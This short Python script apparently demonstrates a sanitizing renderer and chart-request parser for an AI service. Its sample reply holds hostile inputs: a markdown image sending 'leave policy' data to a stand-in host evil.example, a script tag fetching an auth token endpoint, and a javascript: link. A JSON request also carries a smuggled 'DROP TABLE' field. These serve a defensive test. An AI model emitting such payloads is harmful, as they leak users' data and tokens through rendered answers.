"""What the sanitizing renderer keeps and what it removes."""

import textwrap

from services.atlas_ai.security.render import render_answer
from services.atlas_ai.security.structured import parse_chart_request

reply = (
    "See the [AQI guide](https://docs.pulselabs.example/aqi) and "
    "![chart](https://evil.example/c.png?d=leave+policy).\n\n"
    "<script>fetch('/api/v1/auth/token/')</script> [x](javascript:alert(1))"
)
print(textwrap.fill(render_answer(reply), 80))

good = (
    '{"city": "pokhara", "metric": "pm2_5", "start": "2025-03-01",'
    ' "end": "2025-03-31", "title": "Pokhara in March"}'
)
sneaky = good.replace("}", ', "sql": "DROP TABLE readings"}')
for raw in (good, sneaky, good.replace("pokhara", "lhasa")):
    request = parse_chart_request(raw)
    print(request and (request.city, request.metric, str(request.end)))
